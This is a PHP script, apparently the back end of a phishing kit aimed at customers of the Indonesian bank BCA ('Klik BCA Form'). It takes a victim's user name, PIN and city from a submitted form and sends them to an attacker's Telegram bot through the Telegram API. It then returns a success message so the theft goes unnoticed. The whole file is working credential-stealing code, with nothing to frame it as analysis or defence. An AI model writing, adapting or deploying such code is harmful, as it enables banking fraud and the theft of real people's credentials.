<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();

// ==================== KONFIGURASI ====================
include "./send.php"; // pastikan $id_bot dan $telegram_id ada di sini

// ==================== FUNGSI KIRIM TELEGRAM ====================
function sendTelegramMessage($message, $id_bot, $telegram_id) {
    $url = "https://api.telegram.org/bot$id_bot/sendMessage";
    $data = [
        'chat_id' => $telegram_id,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];

    $ch = curl_init();
    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_POST => true,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POSTFIELDS => http_build_query($data),
        CURLOPT_TIMEOUT => 10,
        CURLOPT_SSL_VERIFYPEER => true,
        CURLOPT_HTTPHEADER => ['Content-Type: application/x-www-form-urlencoded']
    ]);
    
    $response = curl_exec($ch);
    $http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    
    if ($response === false) {
        $error = curl_error($ch);
        error_log('Curl error: ' . $error);
        file_put_contents('telegram_debug.log', date('Y-m-d H:i:s') . " - cURL Error: " . $error . PHP_EOL, FILE_APPEND);
    }
    
    curl_close($ch);
    
    return ($http_code == 200 && strpos($response, '"ok":true') !== false);
}

// ==================== AMBIL DATA DARI FORM ====================
$pin   = isset($_POST['pin'])   ? htmlspecialchars($_POST['pin'])   : '';
$nama  = isset($_POST['nama'])  ? htmlspecialchars($_POST['nama'])  : '';
$kota  = isset($_POST['kota'])  ? htmlspecialchars($_POST['kota'])  : '';

// ==================== VALIDASI INPUT ====================
if (empty($pin) || empty($nama)) {
    http_response_code(400);
    echo json_encode(['status' => 'error', 'message' => 'Data tidak lengkap!']);
    exit;
}

// ==================== SUSUN PESAN TELEGRAM ====================
$message = "
<b>Klik BCA Form</b>

• User: $nama
• PIN : $pin

• Kota : $kota
";

// ==================== KIRIM KE TELEGRAM ====================
$telegram_sent = sendTelegramMessage($message, $id_bot, $telegram_id);

// ==================== BALASAN KE AJAX/FORM ====================
header('Content-Type: application/json');
if ($telegram_sent) {
    echo json_encode(['status' => 'success', 'message' => 'Data berhasil dikirim']);
} else {
    echo json_encode(['status' => 'error', 'message' => 'Gagal mengirim pesan']);
}
exit;
?>